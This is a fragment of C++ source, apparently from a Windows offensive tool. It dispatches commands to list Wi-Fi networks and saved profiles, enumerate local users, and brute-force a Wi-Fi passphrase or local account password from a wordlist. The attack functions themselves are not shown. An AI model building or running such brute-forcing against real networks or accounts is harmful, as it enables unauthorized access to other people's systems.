        if (cmd == "wifi-list") {
            wifiList(c);
        }
        else if (cmd == "wifi-saved") {
            wifiSaved(c);
        }
        else {
            std::string ssid = argValue(argc, argv, "--ssid");
            std::string wl = argValue(argc, argv, "--wordlist");
            auto words = getWords(wl);
            if (words.empty()) { std::printf("  %s[-] не указан словарь и не включен --gen%s\n", CLR_RED, CLR_RST); rc = 1; }
            else if (dry) { std::printf("  dry-run: %zu кандидатов\n", words.size()); rc = 0; }
            else { rc = wifiBrute(c, ssid, words, delayMs); }
        }
        wlanClose(c);
        return rc;
    }

    if (cmd == "users") {
        for (auto& n : localUsers()) std::printf("  ● %s\n", narrow(n).c_str());
        return 0;
    }

    if (cmd == "account-brute") {
        std::string user = argValue(argc, argv, "--user");
        std::string wl = argValue(argc, argv, "--wordlist");
        auto words = getWords(wl);
        if (words.empty()) { std::printf("  %s[-] не указан словарь и не включен --gen%s\n", CLR_RED, CLR_RST); return 1; }
        if (dry) { std::printf("  dry-run: %zu кандидатов\n", words.size()); return 0; }
        return accountBrute(user, words, delayMs);
    }

    usage();
    return 1;
}